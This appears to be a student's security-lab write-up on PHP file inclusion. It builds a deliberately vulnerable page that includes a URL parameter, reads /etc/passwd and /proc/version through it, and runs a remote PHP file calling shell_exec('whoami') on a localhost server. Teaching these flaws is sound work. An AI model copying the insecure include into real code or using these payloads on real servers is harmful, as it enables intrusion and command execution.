# Navigation
## Overview
In this lab, we worked to run some exploit a web server making use of PHP functionalities
## Objectives
## Completing the lab
### Part 01 - Setting up the web servers

```
mkdir file-inclusion
cd file-inclusion
nano index.php
```

Fill with the following content:

```
<a href="index.php?page=page1.html"><button>page1</button></a><br/>
<a href="index.php?page=page2.html"><button>page2</button></a><br/>
<a href="index.php?page=page3.html"><button>page3</button></a><br/>
<?php
$page = $_GET['page'];
echo "<div>";
if(isset($page))
{
 
  include("$page");
}
else
{
  echo "<p>select a page</p>";
}
echo "</div>";
?>
```

Save & quit

```
wget https://raw.githubusercontent.com/Isaiah-River/SEC-480/refs/heads/main/week2/file-inclusion/page1.html
wget https://raw.githubusercontent.com/Isaiah-River/SEC-480/refs/heads/main/week2/file-inclusion/page2.html
wget https://raw.githubusercontent.com/Isaiah-River/SEC-480/refs/heads/main/week2/file-inclusion/page3.html
php -S 127.0.0.1:9000
```

Navigate to `127.0.0.1:9000`, here I ensured I was able to navigate to my pages. After this, I adjusted my url to serve the page `/etc/passwd` instead, I  took a screenshot for my first deliverable:


<img src="https://github.com/user-attachments/assets/c11ebf24-79d4-479a-8496-ded39af97f57" />

I then adjusted the url to server `/proc/version` instead, and took a screenshot for my second deliverable:

<img src="https://github.com/user-attachments/assets/5c6bd369-f940-4226-8234-e7790480afb5" />

```
cp page1.html rfi.html
cp /etc/php/8.4/cli/php.ini .

nano php.ini
```

Here I changed the `allow_url_include` flag to on.

<img  src="https://github.com/user-attachments/assets/0d72e814-9fe1-41c4-9c90-21ff7907af4b" />

After this I ran the following commands:

```
python3 -m http.server 8000

# Open new terminal
php -S 127.0.0.1:9000 -c php.ini
```

I then navigated to `http://127.0.0.1:9000/index.php?page=http://127.0.0.1:8000/rfi.html` and took a screenshot for my third deliverable:

<img alt="{DC14240C-1973-4E97-8659-6C9E5C439B67}" src="https://github.com/user-attachments/assets/85298f50-ece6-40d5-84ad-9a8ccaf5f415" />

After this I created a new PHP file named `rfi.php` with the following content:

```
<?php
echo "<pre>";
$output = shell_exec('whoami 2>&1');
echo htmlspecialchars($output);
echo "</pre>";
?>
```

I then navigated to `http://127.0.0.1:9000/index.php?page=http://127.0.0.1:8000/rfi.php` which executed my command. I took a screenshot for my fourth deliverable:

<img alt="{E9E4B365-DDA5-4B76-92B0-CC750FCF09AD}" src="https://github.com/user-attachments/assets/427484dc-77e0-4a3c-97b2-70b14d2be95e" />

